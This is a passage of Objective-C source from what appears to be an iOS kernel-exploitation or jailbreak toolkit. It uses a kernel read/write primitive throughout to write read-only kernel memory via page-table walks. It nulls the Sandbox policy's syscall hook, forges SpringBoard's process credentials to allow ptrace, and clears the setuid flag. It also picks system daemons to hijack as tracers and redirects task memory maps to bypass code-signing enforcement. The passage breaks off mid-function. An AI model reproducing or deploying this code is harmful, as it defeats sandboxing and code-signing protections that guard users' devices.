                    @"EPDIAG lflag ambiguous off=0x%x and 0x%x",
                    kBase + found, kBase + off]);
            }
            found = kBase + off;
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPDIAG lflag discover denyRet=%d denyErrno=%d off=0x%x",
        denyRet, denyErrno, found >= 0 ? found : 0]);
    return found;
}

static uint64_t gEPLFlagProc = 0;
static uint32_t gEPLFlagOffset = 0;

static BOOL EPEnsureLPPWait(TCKernel *kernel, uint64_t proc) {
    if (gEPLFlagProc != proc || gEPLFlagOffset == 0) {
        int off = EPDiscoverProcLFlag(kernel, proc);
        if (off < 0) return NO;
        gEPLFlagProc = proc;
        gEPLFlagOffset = (uint32_t)off;
    }
    uint64_t addr = proc + (uint64_t)gEPLFlagOffset;
    uint32_t cur = [kernel read32OrZero:addr];
    uint32_t next = (cur & ~EP_P_LNOATTACH) | EP_P_LPPWAIT;
    BOOL lfOK = YES;
    if (cur == next) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG lflag already armed off=0x%x addr=0x%llx value=0x%x",
            gEPLFlagOffset, (unsigned long long)addr, cur]);
    } else {
        BOOL wrote = [kernel writeBuffer:addr input:&next size:4];
        uint32_t back = [kernel read32OrZero:addr];
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG lflag write off=0x%x addr=0x%llx cur=0x%x next=0x%x wrote=%d back=0x%x",
            gEPLFlagOffset, (unsigned long long)addr, cur, next, wrote, back]);
        lfOK = wrote && back == next;
    }
    uint64_t pflagAddr = proc + (uint64_t)gEPLFlagOffset - 4;
    uint32_t pflag = [kernel read32OrZero:pflagAddr];
    uint32_t pflagNext = pflag & ~0x00000100u; /* P_SUGID */
    BOOL pfWrote = YES;
    if (pflagNext != pflag) {
        pfWrote = [kernel writeBuffer:pflagAddr input:&pflagNext size:4];
    }
    uint32_t pflagBack = [kernel read32OrZero:pflagAddr];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPDIAG pflag addr=0x%llx before=0x%x after=0x%x wrote=%d sugid=%u",
        (unsigned long long)pflagAddr, pflag, pflagBack, pfWrote,
        (pflagBack & 0x100u) ? 1 : 0]);
    return lfOK && pfWrote && pflagBack == pflagNext;
}

/* Kernel TTBR1 translation-table root globals located statically in XNU
 * 24A446 pmap_bootstrap (adrp/ldr/stp pattern): cpu_tte (root VA) and
 * cpu_ttep (root PA). 47-bit VA / 16 KiB granule -> indices at shifts
 * 36, 25, 14 (11 bits each). */
#define EP_CPU_TTE_STATIC  0xfffffe0007d95a20ULL
#define EP_CPU_TTEP_STATIC 0xfffffe0007d95a18ULL
#define EP_PTE_PAGE_MASK   0x0000ffffffffc000ULL
#define EP_SANDBOX_TEXT_STATIC 0xfffffe000a854670ULL
#define EP_SANDBOX_TEXT_SIZE   0x3a924ULL

static uint64_t EPApertureAlias(TCKernel *kernel, uint64_t physical) {
    (void)kernel;
    uint64_t alias = 0;
    if (krw_kphys_alias(physical & ~0x3fffULL, &alias) != KRWStatusOK)
        return 0;
    return alias;
}

static BOOL EPKernelVAToPA(TCKernel *kernel, uint64_t kva, uint64_t *paOut,
                           NSString **why) {
    uint64_t rootVA = 0, rootPA = 0;
    if (!EPRead(kernel, EP_CPU_TTE_STATIC + kernel.kernelSlide, &rootVA, 8) ||
        !EPRead(kernel, EP_CPU_TTEP_STATIC + kernel.kernelSlide, &rootPA, 8)) {
        if (why) *why = @"cpu_tte/cpu_ttep unreadable";
        return NO;
    }
    rootVA = EPNormalizePointer(rootVA);
    if (!EPIsKernelPointer(rootVA) || !rootPA || (rootPA & 0x3fff) ||
        ((rootVA & 0x3fff) != (rootPA & 0x3fff))) {
        if (why) *why = [NSString stringWithFormat:
            @"invalid kernel root VA=0x%llx PA=0x%llx", rootVA, rootPA];
        return NO;
    }
    uint64_t tableVA = rootVA;
    for (int level = 0; level < 3; ++level) {
        uint64_t index = (kva >> (36 - level * 11)) & 0x7ffULL;
        uint64_t entry = 0;
        if (!EPRead(kernel, tableVA + index * 8, &entry, 8)) {
            if (why) *why = [NSString stringWithFormat:
                @"level %d table read failed at 0x%llx",
                level, (unsigned long long)(tableVA + index * 8)];
            return NO;
        }
        uint64_t kind = entry & 3;
        if (kind == 1) {
            if (level == 2) {
                *paOut = (entry & 0x0000fffffe000000ULL) |
                    (kva & 0x1ffffffULL);
                return YES;
            }
            if (level == 1) {
                *paOut = (entry & 0x0000fff000000000ULL) |
                    (kva & 0xfffffffffULL);
                return YES;
            }
            if (why) *why = @"level-0 block mapping";
            return NO;
        }
        if (kind != 3) {
            if (why) *why = [NSString stringWithFormat:
                @"level %d entry 0x%llx invalid", level,
                (unsigned long long)entry];
            return NO;
        }
        uint64_t nextPA = entry & EP_PTE_PAGE_MASK;
        if (level == 2) {
            *paOut = nextPA | (kva & 0x3fffULL);
            return YES;
        }
        uint64_t alias = EPApertureAlias(kernel, nextPA);
        if (!alias) {
            if (why) *why = [NSString stringWithFormat:
                @"no aperture alias for table PA=0x%llx level=%d",
                (unsigned long long)nextPA, level];
            return NO;
        }
        tableVA = alias;
    }
    return NO;
}

/* Write through the kernel physical aperture alias. The target page may be a
 * read-only kext __DATA_CONST page in its normal kernel mapping; the aperture
 * alias is the writable mapping XNU uses for page tables. */
static BOOL EPWriteKernelRO(TCKernel *kernel, uint64_t kva,
                            const void *data, size_t size) {
    uint64_t pa = 0;
    NSString *why = nil;
    if (!EPKernelVAToPA(kernel, kva, &pa, &why)) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPPATCH walk failed kva=0x%llx why=%@",
            (unsigned long long)kva, why ?: @"unknown"]);
        return NO;
    }
    uint64_t page = pa & ~0x3fffULL;
    uint64_t alias = EPApertureAlias(kernel, page);
    if (!alias) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPPATCH no aperture alias kva=0x%llx pa=0x%llx",
            (unsigned long long)kva, (unsigned long long)pa]);
        return NO;
    }
    uint64_t target = alias + (pa & 0x3fffULL);
    uint8_t expect[32] = {0}, observed[32] = {0};
    EPRead(kernel, kva, expect, sizeof(expect) < size ? sizeof(expect) : size);
    EPRead(kernel, target, observed, sizeof(observed) < size ? sizeof(observed) : size);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPPATCH alias kva=0x%llx pa=0x%llx page=0x%llx alias=0x%llx target=0x%llx",
        (unsigned long long)kva, (unsigned long long)pa,
        (unsigned long long)page, (unsigned long long)alias,
        (unsigned long long)target]);
    if (memcmp(expect, observed, sizeof(expect) < size ? sizeof(expect) : size) != 0) {
        TCTweakCoreWatcherLog(@"EPPATCH alias content mismatch; aborting");
        return NO;
    }
    BOOL wrote = [kernel writeBuffer:target input:data size:size];
    uint8_t back[32] = {0};
    BOOL backOK = EPRead(kernel, target, back, sizeof(back) < size ? sizeof(back) : size);
    uint64_t backWord = 0;
    memcpy(&backWord, back, sizeof(backWord));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPPATCH aperture write wrote=%d backOK=%d first=0x%llx",
        wrote, backOK, (unsigned long long)backWord]);
    return wrote && backOK;
}

/* Locate a MAC policy's ops table from the runtime policy list. */
__attribute__((unused)) static uint64_t EPFindPolicyOps(TCKernel *kernel, const char *want) {
    uint64_t listAddr = 0xfffffe0007e9b0c0ULL + kernel.kernelSlide;
    uint32_t hdr[6] = {0};
    uint64_t entriesRaw = 0;
    if (!EPRead(kernel, listAddr, hdr, sizeof(hdr))) return 0;
    if (!EPRead(kernel, listAddr + 0x18, &entriesRaw, 8)) return 0;
    uint64_t entries = EPNormalizePointer(entriesRaw);
    if (!EPIsKernelPointer(entries)) return 0;
    uint32_t count = hdr[2] + 1;
    if (count > 8) count = 8;
    for (uint32_t i = 0; i < count; ++i) {
        uint64_t mpcRaw = 0, nameRaw = 0, opsRaw = 0;
        if (!EPRead(kernel, entries + (uint64_t)i * 8, &mpcRaw, 8) ||
            !mpcRaw) continue;
        uint64_t mpc = EPNormalizePointer(mpcRaw);
        if (!EPIsKernelPointer(mpc)) continue;
        char name[32] = {0};
        if (EPRead(kernel, mpc, &nameRaw, 8)) {
            uint64_t np = EPNormalizePointer(nameRaw);
            if (EPIsKernelPointer(np)) {
                (void)EPRead(kernel, np, name, sizeof(name) - 1);
            }
        }
        if (strstr(name, want)) {
            if (EPRead(kernel, mpc + 0x20, &opsRaw, 8)) {
                uint64_t ops = EPNormalizePointer(opsRaw);
                if (EPIsKernelPointer(ops)) return ops;
            }
        }
    }
    return 0;
}

/* Null Sandbox's mpo_proc_check_syscall_unix hook (mac_policy_ops+0x3e0) in
 * the read-only kext __DATA_CONST ops table via its writable physical
 * aperture alias. This lifts the protobox syscall allowlist (which blocks
 * SYS_ptrace from SpringBoard) while leaving Sandbox's other hooks intact. */
static BOOL EPTryPatchSandboxSyscallHook(TCKernel *kernel) {
    uint64_t listAddr = 0xfffffe0007e9b0c0ULL + kernel.kernelSlide;
    uint32_t hdr[6] = {0};
    uint64_t entriesRaw = 0;
    if (!EPRead(kernel, listAddr, hdr, sizeof(hdr)) ||
        !EPRead(kernel, listAddr + 0x18, &entriesRaw, sizeof(entriesRaw))) {
        TCTweakCoreWatcherLog(@"EPPATCH policy list unreadable");
        return NO;
    }
    uint64_t entries = EPNormalizePointer(entriesRaw);
    uint32_t count = hdr[2] + 1;
    if (count > 8) count = 8;
    uint64_t sandboxOps = 0;
    for (uint32_t i = 0; i < count && EPIsKernelPointer(entries); ++i) {
        uint64_t mpcRaw = 0, namePtrRaw = 0, opsRaw = 0;
        char name[32] = {0};
        if (!EPRead(kernel, entries + (uint64_t)i * 8, &mpcRaw, 8) ||
            !mpcRaw) continue;
        uint64_t mpc = EPNormalizePointer(mpcRaw);
        if (!EPIsKernelPointer(mpc)) continue;
        if (EPRead(kernel, mpc, &namePtrRaw, 8)) {
            uint64_t np = EPNormalizePointer(namePtrRaw);
            if (EPIsKernelPointer(np)) {
                (void)EPRead(kernel, np, name, sizeof(name) - 1);
            }
        }
        if (strstr(name, "Sandbox")) {
            if (EPRead(kernel, mpc + 0x20, &opsRaw, 8)) {
                sandboxOps = EPNormalizePointer(opsRaw);
            }
            break;
        }
    }
    if (!EPIsKernelPointer(sandboxOps)) {
        TCTweakCoreWatcherLog(@"EPPATCH Sandbox ops not found");
        return NO;
    }
    uint64_t hook = 0;
    if (!EPRead(kernel, sandboxOps + 0x3e0, &hook, 8)) {
        TCTweakCoreWatcherLog(@"EPPATCH hook read failed");
        return NO;
    }
    uint64_t hookNorm = EPNormalizePointer(hook);
    uint64_t textLo = EP_SANDBOX_TEXT_STATIC + kernel.kernelSlide;
    uint64_t textHi = textLo + EP_SANDBOX_TEXT_SIZE;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPPATCH sandbox ops=0x%llx hook3e0=0x%llx norm=0x%llx range=[0x%llx,0x%llx)",
        (unsigned long long)sandboxOps, (unsigned long long)hook,
        (unsigned long long)hookNorm, (unsigned long long)textLo,
        (unsigned long long)textHi]);
    if (hookNorm < textLo || hookNorm >= textHi) {
        TCTweakCoreWatcherLog(@"EPPATCH hook not in Sandbox __TEXT_EXEC; aborting");
        return NO;
    }
    if (hook == 0) {
        TCTweakCoreWatcherLog(@"EPPATCH hook already null");
        return YES;
    }
    /* Validate the VA->PA->aperture write path on a harmless writable global
     * (msgbufp pointer at 0xfffffe000b646748) by rewriting its current value. */
    uint64_t msgbufSlot = 0xfffffe000b646748ULL + kernel.kernelSlide;
    uint64_t msgbufValue = 0;
    if (EPRead(kernel, msgbufSlot, &msgbufValue, 8) && msgbufValue) {
        BOOL probeOK = EPWriteKernelRO(kernel, msgbufSlot, &msgbufValue, 8);
        uint64_t msgbufAgain = 0;
        (void)EPRead(kernel, msgbufSlot, &msgbufAgain, 8);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPPATCH RW probe msgbufp=0x%llx same=0x%llx writePathOK=%d",
            (unsigned long long)msgbufValue,
            (unsigned long long)msgbufAgain,
            probeOK && msgbufAgain == msgbufValue]);
        if (!probeOK || msgbufAgain != msgbufValue) return NO;
    }
    uint64_t zero = 0;
    BOOL ok = EPWriteKernelRO(kernel, sandboxOps + 0x3e0, &zero, 8);
    uint64_t backVA = ~0ULL;
    (void)EPRead(kernel, sandboxOps + 0x3e0, &backVA, 8);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPPATCH syscall-unix hook nulled ok=%d back=0x%llx",
        ok, (unsigned long long)backVA]);
    return ok && backVA == 0;
}

/* Point SpringBoard's p_proc_ro at a copy stored in the carrier page's
 * kernel aperture alias with syscall_filter_mask = NULL. unix_syscall then
 * skips mac_proc_check_syscall_unix for SpringBoard (systemcalls.c:161),
 * letting its Duo session call ptrace without the protobox allowlist.
 * AMFI's run_cs_invalid check denies SpringBoard (no get-task-allow), so
 * cs_allow_invalid(SpringBoard) returns before touching the forged proc_ro;
 * Hvrizxn (get-task-allow + developer mode) still gets TXM allowsInvalidCode. */
static BOOL gEPProcROForged = NO;
static BOOL gEPForgeAttempted = NO;
static uint64_t gEPSpringBoardProcAddr = 0;
static uint64_t gEPSpringBoardRealRO = 0;

BOOL EPIsSpringBoardProcROForged(void) {
    return gEPProcROForged;
}

void EPRestoreSpringBoardProcRO(TCKernel *kernel) {
    if (!gEPProcROForged || !gEPSpringBoardProcAddr || !kernel.ready) return;
    BOOL wrote = [kernel writeBuffer:gEPSpringBoardProcAddr + 0x18
                               input:&gEPSpringBoardRealRO size:8];
    uint64_t back = 0;
    BOOL readOK = EPRead(kernel, gEPSpringBoardProcAddr + 0x18, &back, 8);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPFORGE restored p_proc_ro wrote=%d back=0x%llx ok=%d",
        wrote, (unsigned long long)back,
        readOK && back == gEPSpringBoardRealRO]);
    if (wrote && readOK && back == gEPSpringBoardRealRO) {
        gEPProcROForged = NO;
    }
}

static BOOL EPForgeSpringBoardProcRO(TCKernel *kernel) {
    if (gEPProcROForged) return YES;
    if (gEPForgeAttempted) return NO;
    gEPForgeAttempted = YES;
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!sb.procAddress) {
        TCTweakCoreWatcherLog(@"EPFORGE SpringBoard proc missing");
        return NO;
    }
    uint64_t rawRO = 0;
    if (!EPRead(kernel, sb.procAddress + 0x18, &rawRO, 8)) return NO;
    uint64_t realRO = EPNormalizePointer(rawRO);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPFORGE sb=%d proc=0x%llx rawRO=0x%llx norm=0x%llx",
        sb.pid, (unsigned long long)sb.procAddress,
        (unsigned long long)rawRO, (unsigned long long)realRO]);
    if (rawRO != realRO || !EPIsKernelPointer(realRO)) {
        TCTweakCoreWatcherLog(@"EPFORGE p_proc_ro looks signed/tagged; aborting");
        return NO;
    }
    uint64_t alias = krw_kcarrier_page_alias();
    if (!alias) {
        TCTweakCoreWatcherLog(@"EPFORGE carrier page alias unavailable");
        return NO;
    }
    const uint64_t forged = alias + 0x1000;
    uint8_t copy[0x80] = {0};
    if (!EPRead(kernel, realRO, copy, sizeof(copy))) {
        TCTweakCoreWatcherLog(@"EPFORGE real proc_ro unreadable");
        return NO;
    }
    uint64_t oldMask = 0;
    memcpy(&oldMask, copy + 0x38, 8);
    uint64_t zero = 0;
    memcpy(copy + 0x38, &zero, 8);
    BOOL wroteCopy = [kernel writeBuffer:forged input:copy
                                    size:sizeof(copy)];
    uint8_t verify[0x80] = {0};
    BOOL verifyOK = wroteCopy &&
        EPRead(kernel, forged, verify, sizeof(verify)) &&
        memcmp(verify, copy, sizeof(copy)) == 0;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPFORGE alias=0x%llx forged=0x%llx oldMask=0x%llx wrote=%d verify=%d",
        (unsigned long long)alias, (unsigned long long)forged,
        (unsigned long long)oldMask, wroteCopy, verifyOK]);
    if (!verifyOK) return NO;
    BOOL wrotePtr = [kernel writeBuffer:sb.procAddress + 0x18
                                   input:&forged size:8];
    uint64_t back = 0;
    BOOL backOK = EPRead(kernel, sb.procAddress + 0x18, &back, 8);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPFORGE p_proc_ro write wrote=%d back=0x%llx ok=%d",
        wrotePtr, (unsigned long long)back, back == forged]);
    if (wrotePtr && backOK && back == forged) {
        gEPProcROForged = YES;
        gEPSpringBoardProcAddr = sb.procAddress;
        gEPSpringBoardRealRO = realRO;
        return YES;
    }
    return NO;
}

/* Return the leaf/block PTE for a kernel VA (47-bit walk). Bit 7 is AP[2]:
 * 0 means EL1-writable, 1 means read-only. */
static BOOL EPKernelLeafInfo(TCKernel *kernel, uint64_t kva,
                             uint64_t *pteOut) {
    uint64_t rootVA = 0, rootPA = 0;
    if (!EPRead(kernel, EP_CPU_TTE_STATIC + kernel.kernelSlide, &rootVA, 8) ||
        !EPRead(kernel, EP_CPU_TTEP_STATIC + kernel.kernelSlide, &rootPA, 8)) {
        return NO;
    }
    rootVA = EPNormalizePointer(rootVA);
    if (!EPIsKernelPointer(rootVA) || !rootPA || (rootPA & 0x3fff) ||
        ((rootVA & 0x3fff) != (rootPA & 0x3fff))) return NO;
    uint64_t tableVA = rootVA;
    for (int level = 0; level < 3; ++level) {
        uint64_t index = (kva >> (36 - level * 11)) & 0x7ffULL;
        uint64_t entry = 0;
        if (!EPRead(kernel, tableVA + index * 8, &entry, 8)) return NO;
        uint64_t kind = entry & 3;
        if (kind == 1 || (kind == 3 && level == 2)) {
            if (pteOut) *pteOut = entry;
            return YES;
        }
        if (kind != 3) return NO;
        uint64_t alias = EPApertureAlias(kernel, entry & EP_PTE_PAGE_MASK);
        if (!alias) return NO;
        tableVA = alias;
    }
    return NO;
}

BOOL EPKernelLeafInfoPublic(TCKernel *kernel, uint64_t kva,
                            uint64_t *pteOut) {
    return EPKernelLeafInfo(kernel, kva, pteOut);
}

/* Dump proc_ro fields and inspect the per-process syscall filter mask.
 * systemcalls.c skips mac_proc_check_syscall_unix() for syscalls whose bit is
 * set in proc_ro->syscall_filter_mask (or when the mask pointer is NULL).
 * For SpringBoard, setting bit SYS_ptrace(26) lets its Duo session issue
 * ptrace without tripping the protobox syscall-unix allowlist. */
static void EPInspectProcROAndMask(TCKernel *kernel, uint64_t proc,
                                   const char *who, BOOL tryPatch) {
    uint64_t procRO = 0;
    if (!proc || !EPRead(kernel, proc + 0x18, &procRO, 8)) return;
    procRO = EPNormalizePointer(procRO);
    if (!EPIsKernelPointer(procRO)) return;
    uint64_t q[8] = {0};
    if (!EPRead(kernel, procRO + 0x20, q, sizeof(q))) return;
    NSMutableString *qs = [NSMutableString string];
    for (int i = 0; i < 8; ++i) {
        [qs appendFormat:@"0x%02x=0x%llx ", 0x20 + i * 8,
            (unsigned long long)q[i]];
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMASK %s procRO=0x%llx %@", who,
        (unsigned long long)procRO, qs]);
    uint64_t rawMask = q[3]; /* +0x38 */
    uint64_t mask = EPNormalizePointer(rawMask);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMASK %s maskRaw=0x%llx norm=0x%llx", who,
        (unsigned long long)rawMask, (unsigned long long)mask]);
    if (!EPIsKernelPointer(mask)) return;
    uint8_t bytes[80] = {0};
    if (!EPRead(kernel, mask, bytes, sizeof(bytes))) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMASK %s mask unreadable", who]);
        return;
    }
    unsigned bits = 0;
    NSMutableString *hb = [NSMutableString string];
    for (int i = 0; i < 80; ++i) {
        bits += __builtin_popcount(bytes[i]);
        if (i < 24) [hb appendFormat:@"%02x", bytes[i]];
    }
    uint64_t pte = 0;
    BOOL pteOK = EPKernelLeafInfo(kernel, mask, &pte);
    BOOL writable = pteOK && ((pte >> 7) & 1) == 0;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMASK %s head=%@ bits=%u bit26=%u pte=0x%llx pteOK=%d writable=%d",
        who, hb, bits, (bytes[3] >> 2) & 1,
        (unsigned long long)pte, pteOK, writable]);
    if (tryPatch && pteOK && writable && bits >= 8 && bits <= 620 &&
        (bytes[3] & 0x04) == 0) {
        uint8_t value = bytes[3] | 0x04;
        BOOL wrote = [kernel writeBuffer:mask + 3 input:&value size:1];
        uint8_t back = 0;
        BOOL backOK = EPRead(kernel, mask + 3, &back, 1);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMASK %s patched bit26 wrote=%d backOK=%d byte=0x%02x bit26=%u",
            who, wrote, backOK, back, (back >> 2) & 1]);
    }
}

static void EPTryPatchSpringBoardSyscallMask(TCKernel *kernel) {
    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    EPInspectProcROAndMask(kernel, selfInfo.procAddress, "self", NO);
    EPInspectProcROAndMask(kernel, sb.procAddress, "SpringBoard", YES);
}

NSArray<NSString *> *EPCollectMaskTracerCandidates(TCKernel *kernel) {
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    sandbox_check_fn sc = (sandbox_check_fn)dlsym(RTLD_DEFAULT,
                                                  "sandbox_check");
    NSArray<TCProcessInfo *> *mobiles =
        [TCProcess.shared mobileProcesses];
    unsigned withMask = 0, bit26Ones = 0, allowed = 0;
    for (TCProcessInfo *pi in mobiles) {
        if (!pi.procAddress || pi.pid == getpid()) continue;
        if ([pi.name isEqualToString:@"SpringBoard"] ||
            [pi.name isEqualToString:@"Hvrizxn"]) continue;
        uint64_t procRO = 0;
        if (!EPRead(kernel, pi.procAddress + 0x18, &procRO, 8)) continue;
        procRO = EPNormalizePointer(procRO);
        if (!EPIsKernelPointer(procRO)) continue;
        uint64_t rawMask = 0;
        if (!EPRead(kernel, procRO + 0x38, &rawMask, 8)) continue;
        uint64_t mask = EPNormalizePointer(rawMask);
        if (!EPIsKernelPointer(mask)) continue;
        uint8_t b[8] = {0};
        if (!EPRead(kernel, mask, b, sizeof(b))) continue;
        withMask++;
        if ((b[3] & 0x04) == 0) continue;
        bit26Ones++;
        int sd = sc ? sc(pi.pid, "system-debug", 0) : -99;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMASK SCAN cand=%@ pid=%d uid=%u bit26=1 sysdebug=%d",
            pi.name, pi.pid, (unsigned)pi.uid, sd]);
        if (sd == 0) {
            allowed++;
            if (![candidates containsObject:pi.name] &&
                candidates.count < 12) {
                [candidates addObject:pi.name];
            }
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMASK SCAN done mobile=%lu withMask=%u bit26=%u both=%u candidates=%lu",
        (unsigned long)mobiles.count, withMask, bit26Ones, allowed,
        (unsigned long)candidates.count]);
    return candidates;
}

/* Walk every process (any uid) and find ptrace-capable tracers: either
 * syscall_filter_mask == NULL (unix_syscall skips mac_proc_check_syscall_unix)
 * or bit 26 set, and the process sandbox allows system-debug. Prefer daemons
 * that are likely busy so the Duo thread hijack catches them in userland. */
NSArray<TCProcessInfo *> *EPCollectAllMaskTracerCandidates(TCKernel *kernel) {
    NSMutableArray<TCProcessInfo *> *found = [NSMutableArray array];
    NSMutableArray<TCProcessInfo *> *rest = [NSMutableArray array];
    NSArray<NSString *> *priority = @[
        @"usbmuxd", @"lockdownd", @"logd", @"configd", @"notifyd",
        @"powerd", @"runningboardd", @"syslogd", @"mobileassetd",
        @"nsurlsessiond", @"cloudd", @"rapportd", @"sharingd",
        @"locationd", @"timed", @"coreduetd", @"mDNSResponder",
        @"appleaccountd", @"akd", @"symptomsd", @"suggestd",
        @"parsecd", @"duetexpertd", @"backboardd",
    ];
    NSSet<NSString *> *skip = [NSSet setWithArray:@[
        @"launchd", @"kernel_task", @"Hvrizxn", @"SpringBoard",
        @"watchdogd", @"thermalmonitord", @"amfid", @"securityd",
    ]];
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    sandbox_check_fn sc = (sandbox_check_fn)dlsym(RTLD_DEFAULT,
                                                  "sandbox_check");
    NSArray<TCProcessInfo *> *all = [TCProcess.shared allProcesses];
    unsigned maskOKCount = 0, nullMask = 0, bit26Ones = 0;
    unsigned sysdebugAllowed = 0, candidates = 0;
    for (TCProcessInfo *pi in all) {
        if (!pi.procAddress || pi.pid <= 1 || pi.pid == getpid()) continue;
        if (!pi.name.length || [skip containsObject:pi.name]) continue;
        uint64_t procRO = 0;
        if (!EPRead(kernel, pi.procAddress + 0x18, &procRO, 8)) continue;
        procRO = EPNormalizePointer(procRO);
        if (!EPIsKernelPointer(procRO)) continue;
        uint64_t rawMask = 0;
        if (!EPRead(kernel, procRO + 0x38, &rawMask, 8)) continue;
        uint64_t mask = EPNormalizePointer(rawMask);
        BOOL isNull = (rawMask == 0);
        BOOL maskOK = isNull;
        if (!isNull) {
            if (!EPIsKernelPointer(mask)) continue;
            uint8_t b[8] = {0};
            if (!EPRead(kernel, mask, b, sizeof(b))) continue;
            maskOK = (b[3] & 0x04) != 0;
        }
        if (!maskOK) continue;
        maskOKCount++;
        if (isNull) nullMask++; else bit26Ones++;
        int sd = sc ? sc(pi.pid, "system-debug", 0) : -99;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPSCAN maskOK cand=%@ pid=%d uid=%u kind=%@ sysdebug=%d",
            pi.name, pi.pid, (unsigned)pi.uid,
            isNull ? @"null" : @"bit26", sd]);
        if (sd != 0) continue;
        sysdebugAllowed++;
        candidates++;
        if ([priority containsObject:pi.name]) {
            [found addObject:pi];
        } else {
            [rest addObject:pi];
        }
    }
    [found addObjectsFromArray:rest];
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPSCAN done all=%lu maskOK=%u null=%u bit26=%u sysdebug=%u candidates=%lu",
        (unsigned long)all.count, maskOKCount, nullMask, bit26Ones,
        sysdebugAllowed, (unsigned long)found.count]);
    return found;
}

BOOL EPReadProcTXMAllows(TCKernel *kernel, uint64_t procAddress,
                         uint64_t *allowsOut) {
    if (!kernel.ready || !procAddress || !allowsOut) return NO;
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, procAddress, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    uint64_t pmapRaw = 0, pmap = 0, txmRaw = 0, txm = 0;
    if (map) (void)EPRead(kernel, map + 0x58, &pmapRaw, 8);
    pmap = EPNormalizePointer(pmapRaw);
    if (EPIsKernelPointer(pmap))
        (void)EPRead(kernel, pmap + 0x88, &txmRaw, 8);
    txm = EPNormalizePointer(txmRaw);
    if (!EPIsKernelPointer(txm)) return NO;
    uint64_t allows = 0;
    if (!EPRead(kernel, txm + 0x30, &allows, 8)) return NO;
    *allowsOut = allows;
    return YES;
}

/* p_pid is immediately followed by char p_stat (SRUN=2, SSTOP=4). */
static int EPFindProcStatOffset(TCKernel *kernel, uint64_t proc, pid_t pid) {
    uint8_t buf[0x500] = {0};
    if (!EPRead(kernel, proc, buf, sizeof(buf))) return -1;
    for (int off = 0x20; off + 8 < (int)sizeof(buf); off += 4) {
        uint32_t v = 0;
        memcpy(&v, buf + off, 4);
        if (v != (uint32_t)pid) continue;
        uint8_t st = buf[off + 4];
        if (st >= 1 && st <= 5) return off + 4;
    }
    return -1;
}

/*
 * The process currently hijacked by the Duo general session (tracer) calls
 * ptrace(PT_ATTACHEXC, our pid). While the kernel runs cs_allow_invalid() on
 * us, our task->map pointer is temporarily redirected to SpringBoard's
 * vm_map, so TXM's AllowInvalidCode selector (0x29) is applied to
 * SpringBoard's TXM address space. AMFI allows the call because our process
 * carries get-task-allow; the tracer must have SYS_ptrace allowed and its
 * sandbox must permit system-debug.
 */
BOOL TCExecTracerAttachProbe(pid_t tracerPid, NSString **summary,
                             NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(101, @"KRW is not ready");
        return NO;
    }
    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    TCProcessInfo *sb = [TCProcess.shared processNamed:@"SpringBoard"];
    if (!selfInfo.procAddress || !sb.procAddress) {
        if (error) *error = EPError(102, @"proc lookup failed");
        return NO;
    }
    uint64_t selfProc = selfInfo.procAddress, sbProc = sb.procAddress;
    uint64_t selfTask = EPTaskForProc(kernel, selfProc, NULL);
    uint64_t selfMap = selfTask ? EPMapForTask(kernel, selfTask) : 0;
    uint64_t sbTask = EPTaskForProc(kernel, sbProc, NULL);
    uint64_t sbMap = sbTask ? EPMapForTask(kernel, sbTask) : 0;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRACER begin tracer=%d selfProc=0x%llx selfTask=0x%llx selfMap=0x%llx "
        @"sbProc=0x%llx sbTask=0x%llx sbMap=0x%llx",
        (int)tracerPid, (unsigned long long)selfProc,
        (unsigned long long)selfTask, (unsigned long long)selfMap,
        (unsigned long long)sbProc, (unsigned long long)sbTask,
        (unsigned long long)sbMap]);
    if (!selfTask || !selfMap || !sbTask || !sbMap) {
        if (error) *error = EPError(103, @"task/map resolution failed");
        return NO;
    }
    BOOL lpOK = EPEnsureLPPWait(kernel, selfProc);
    uint32_t lflagOff = gEPLFlagOffset;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPTRACER lflag armed=%d off=0x%x lpOK=%d",
        lflagOff != 0, lflagOff, lpOK]);
    if (!lpOK || !lflagOff) {
        if (error) *error = EPError(104, @"could not arm P_LPPWAIT");
        return NO;
    }
    uint64_t savedPptrRaw = 0;
    uint32_t savedPpid = 0;
    (void)EPRead(kernel, selfProc + 0x10, &savedPptrRaw, 8);
    (void)EPRead(kernel, selfProc + 0x20, &savedPpid, 4);
